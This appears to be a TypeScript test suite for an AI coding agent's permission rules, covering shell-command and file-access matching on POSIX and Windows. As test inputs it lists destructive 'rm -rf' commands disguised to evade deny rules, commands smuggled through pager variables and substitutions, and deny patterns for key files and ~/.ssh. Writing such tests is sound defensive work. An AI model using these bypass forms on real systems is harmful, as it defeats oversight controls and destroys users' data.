  test.each(["write_file:*", "delete:**", "write:*/**", "fs:/**", "edit_file:./*", "delete:**/*"])(
    "catch-all file rules are never saved: %p",
    (rule) => {
      expect(() => checkRuleSafe(rule, POSIX)).toThrow(UnsafeRule);
      expect(() => appendRule(join(dir, "permissions.toml"), rule)).toThrow(UnsafeRule);
    },
  );

  test("pager and editor variables are not auto-allowed", () => {
    for (const v of [
      "PAGER",
      "GIT_PAGER",
      "GIT_EDITOR",
      "EDITOR",
      "VISUAL",
      "LESSOPEN",
      "LESSCLOSE",
      "MANPAGER",
    ]) {
      expect([v, run(ALLOW_GIT, `${v}='rm x' git log`)]).toEqual([v, null]);
    }
  });

  test.each([
    ["for f in a b; do echo $f; done", ["execute:echo *"]],
    ["if test -f x; then ls; fi", ["execute:test *", "execute:ls *"]],
    ["case $x in a) ls;; esac", ["execute:ls *"]],
    ["{ ls; }", ["execute:ls *"]],
  ])("suggested rules skip shell syntax: %p", (command, expected) => {
    expect(suggestRules("execute", { command }, undefined, POSIX)).toEqual(expected);
  });

  test("shell syntax words do not stop allow rules from matching", () => {
    const rules = new Rules({ allow: ["execute:echo *"] }, POSIX);
    expect(run(rules, "for f in a b; do echo $f; done")).toBe("allow");
    // a redirect on the terminator is a write, not syntax
    expect(run(rules, "for f in a; do echo $f; done > out.txt")).toBeNull();
    // a substitution in the header is still checked on its own
    expect(run(rules, "for f in $(rm x); do echo; done")).toBeNull();
  });

  test("isShellSyntax", () => {
    for (const text of [
      "done",
      " fi ",
      "esac",
      "}",
      "for x in a b",
      "for x",
      "select x in",
      "case $x in",
      "case $x in a) ls",
      "for x in\na",
      "case\nx\nin",
    ]) {
      expect([text, isShellSyntax(text)]).toEqual([text, true]);
    }
    for (const text of [
      "for x in $(ls)",
      "case x in > f",
      "for",
      "fori x",
      "for x y",
      "case x\nin a\nb",
      "ls",
    ]) {
      expect([text, isShellSyntax(text)]).toEqual([text, false]);
    }
  });

  test("isShellSyntax stays linear on long headers", () => {
    const text = `case ${" in ".repeat(20000)}\n`;
    const started = performance.now();
    isShellSyntax(`${text}x`);
    isShellSyntax(`for x${" in".repeat(20000)}`);
    expect(performance.now() - started).toBeLessThan(500);
  });

  test("caseInsensitiveFs probes the directory and leaves nothing behind", () => {
    writeFileSync(join(dir, "Probe.txt"), "x");
    expect(caseInsensitiveFs(dir)).toBe(existsSync(join(dir, "PROBE.TXT")));
    rmSync(join(dir, "Probe.txt"));
    caseInsensitiveFs(dir);
    expect(Array.from(new Bun.Glob("**").scanSync({ cwd: dir, dot: true }))).toEqual([]);
    expect(caseInsensitiveFs(join(dir, "missing"))).toBe(true);
  });
});

// --- test_policy_windows.py -------------------------------------------------------

describe("Rules on Windows (test_policy_windows.py)", () => {
  const DENY_RM = new Rules(
    { deny: ["execute:rm *"], allow: ["execute:ls *", "execute:git *"] },
    WINDOWS,
  );
  const DENY_RM_POSIX = new Rules(
    { deny: ["execute:rm *"], allow: ["execute:ls *", "execute:git *"] },
    POSIX,
  );
  const run = (rules: Rules, command: string) => rules.match("execute", { command });

  test.each([
    "RM -rf x",
    "rm.exe -rf x",
    "Rm.EXE -rf x",
    "C:/Git/usr/bin/rm.exe -rf x",
    "/usr/bin/rm -rf x",
    "ENV.EXE rm -rf x",
    'BASH.EXE -c "rm -rf x"',
    "ls && RM.exe x",
    "'C:\\Git\\usr\\bin\\rm.exe' -rf x",
    '"C:\\\\Git\\\\usr\\\\bin\\\\rm.exe" -rf x',
    '"C:\\Git\\usr\\bin\\rm.exe" -rf x',
    "C:\\\\Git\\\\usr\\\\bin\\\\rm.exe -rf x",
    "'C:\\Git\\usr\\bin\\RM' x",
  ])("deny rm cannot be bypassed on Windows: %p", (command) => {
    expect(run(DENY_RM, command)).toBe("deny");
  });

  test("POSIX keeps case-sensitive program names", () => {
    expect(programName("/usr/bin/rm", POSIX)).toBe("rm");
    expect(programName("RM", POSIX)).toBe("RM");
  });

  test("program name on Windows", () => {
    expect(programName("C:/Git/usr/bin/RM.EXE", WINDOWS)).toBe("rm");
    expect(programName("npm.cmd", WINDOWS)).toBe("npm");
  });

  test("allow keeps the path so a local script is not the real tool", () => {
    expect(run(DENY_RM, "./ls.exe -la")).toBeNull();
    expect(run(DENY_RM, "GIT.exe status")).toBe("allow");
  });

  test.each(["cmd", "cmd.exe", "powershell", "pwsh", "wsl", "start", "cygstart", "winpty"])(
    "Windows runners are never allowed: %p",
    (runner) => {
      expect(() => checkRuleSafe(`execute:${runner} *`, WINDOWS)).toThrow(UnsafeRule);
      expect(
        suggestRules("execute", { command: `${runner} /c del x` }, undefined, WINDOWS),
      ).toEqual([]);
    },
  );

  test.each(["cmd", "cmd.exe", "pwsh", "wsl"])(
    "Windows runner rules are refused on every OS: %p",
    (runner) => {
      expect(() => checkRuleSafe(`execute:${runner} *`, POSIX)).toThrow(UnsafeRule);
      expect(() => checkRuleSafe(`execute:${runner} *`, WINDOWS)).toThrow(UnsafeRule);
    },
  );

  test("backslash path is never allowed", () => {
    for (const command of ["'C:\\Git\\usr\\bin\\git.exe' status", "C:\\\\Git\\\\git.exe status"]) {
      expect(run(DENY_RM, command)).toBeNull();
    }
  });

  test.each(["rm -rf x", "RM.EXE x", "C:/x/rm x"])(
    "deny pattern with .exe is folded on Windows: %p",
    (command) => {
      expect(run(new Rules({ deny: ["execute:rm.exe *"] }, WINDOWS), command)).toBe("deny");
    },
  );

  test("ask pattern with .exe is folded on Windows", () => {
    expect(run(new Rules({ ask: ["execute:Git.EXE *"] }, WINDOWS), "git push")).toBe("ask");
  });

  test("deny pattern with .exe is literal on POSIX", () => {
    expect(run(new Rules({ deny: ["execute:rm.exe *"] }, POSIX), "rm x")).toBeNull();
  });

  test("backslash is a plain character on POSIX", () => {
    const rules = new Rules({ deny: ["read_file:secrets\\*.key"], foldCase: true }, POSIX);
    expect(rules.match("read_file", { file_path: "secrets/a.key" })).toBeNull();
  });

  test.each([
    "cmd //c rm -rf x",
    "cmd.exe /c rm -rf x",
    "CMD /K rm x",
    "wsl rm -rf x",
    "powershell -c 'rm -rf x'",
    'pwsh.exe -Command "rm -rf x"',
    "winpty rm -rf x",
    "start rm -rf x",
    "cygstart rm x",
    "ls && cmd //c rm x",
    "env cmd //c rm x",
    '"C:/Windows/System32/cmd.exe" /c rm x',
  ])("Windows runners are asked about when execute has deny rules: %p", (command) => {
    expect(run(DENY_RM, command)).toBe("ask");
  });

  test("Windows runners without deny rules are unchanged", () => {
    expect(run(new Rules({ allow: ["execute:ls *"] }, WINDOWS), "cmd //c dir")).toBeNull();
  });

  test("Windows runner rule does not touch POSIX", () => {
    expect(run(DENY_RM_POSIX, "wsl rm -rf x")).toBeNull();
  });

  test("Windows fnmatch ignores case like ntpath.normcase", () => {
    const real: PolicyPlatform = { windows: true, globIgnoresCase: true };
    const rules = new Rules({ deny: ["read_file:Secrets/*.KEY"] }, real);
    expect(rules.match("read_file", { file_path: "secrets\\a.key" })).toBe("deny");
    expect(rules.match("read_file", { file_path: "SECRETS/A.KEY" })).toBe("deny");
    expect(
      new Rules({ deny: ["read_file:Secrets/*.KEY"] }, WINDOWS).match("read_file", {
        file_path: "secrets/a.key",
      }),
    ).toBeNull();
  });
});

describe("canonicalPattern", () => {
  test("раскрывает буквальное начало абсолютного шаблона, хвост с подстановкой не трогает", () => {
    const dir = mkdtempSync(join(tmpdir(), "шаблон-"));
    const real = realpathSync.native(dir);
    const alias = join(mkdtempSync(join(tmpdir(), "ссылка-")), "к");
    symlinkSync(dir, alias, "junction");
    const fwd = (p: string) => p.replaceAll("\\", "/");
    expect(canonicalPattern(`${fwd(alias)}/a/*.key`)).toBe(`${fwd(real)}/a/*.key`);
    expect(canonicalPattern(`${fwd(alias)}/**`)).toBe(`${fwd(real)}/**`);
    expect(canonicalPattern(fwd(alias))).toBe(fwd(real));
    // уже настоящий путь, относительный шаблон, подстановка сразу после корня — `null`
    expect(canonicalPattern(`${fwd(real)}/**`)).toBeNull();
    expect(canonicalPattern("src/**")).toBeNull();
    expect(canonicalPattern("/*")).toBeNull();
    // `~` — домашний каталог (временный), раскрытый так же
    expect(canonicalPattern("~/.ssh/**", { home: fwd(alias) })).toBe(`${fwd(real)}/.ssh/**`);
    expect(canonicalPattern("~", { home: fwd(alias) })).toBe(fwd(real));
    expect(canonicalPattern("~user/x", { home: fwd(alias) })).toBeNull();
    // `Rules.match`: раскрытый шаблон — только при `outside: true`, абсолютный вид не в счёт
    const rules = new Rules({ deny: ["fs:~/a/**"], home: alias });
    const file = join(real, "a", "k");
    expect(rules.match("read_file", { file_path: file })).toBeNull();
    expect(rules.match("read_file", { file_path: file }, { outside: true })).toBe("deny");
    rmSync(dir, { recursive: true, force: true });
    rmSync(join(alias, ".."), { recursive: true, force: true });
  });
});
